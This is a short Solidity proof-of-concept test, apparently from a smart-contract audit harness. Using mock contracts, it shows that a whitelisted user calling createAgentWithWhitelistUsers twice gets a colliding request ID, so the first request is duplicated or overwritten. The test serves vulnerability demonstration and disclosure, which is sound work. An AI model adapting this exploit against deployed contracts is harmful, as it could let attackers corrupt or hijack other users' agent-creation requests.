// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_205_L06_r3 is ExhibitHarness {
    MockERC721 private nft;
    address private constant USER = address(0xBEEF);
    address private constant ATTACKER = address(0xCAFE);

    string private constant PROPOSAL = "base64Proposal";
    string private constant URL1 = "https://example.com/1";
    string private constant URL2 = "https://example.com/2";

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(USER);
        nft.mint(USER, 1);
        nft.mint(USER, 2);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(USER);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setup();

        vm.prank(USER);
        bytes32 req1 = blueprint.createAgentWithWhitelistUsers(
            projectId, PROPOSAL, workerAddress, URL1, 1
        );

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithWhitelistUsers(bytes32,string,address,string,uint256)",
            projectId,
            PROPOSAL,
            workerAddress,
            URL2,
            2
        );

        vm.prank(USER);
        (bool ok2, bytes memory ret) = address(blueprint).call(data);
        assertTrue(ok2, "second whitelisted create reverted; no duplicate/overwrite");

        bytes32 req2 = abi.decode(ret, (bytes32));
        assertEq(req2, req1, "requestID did not collide");
    }
}
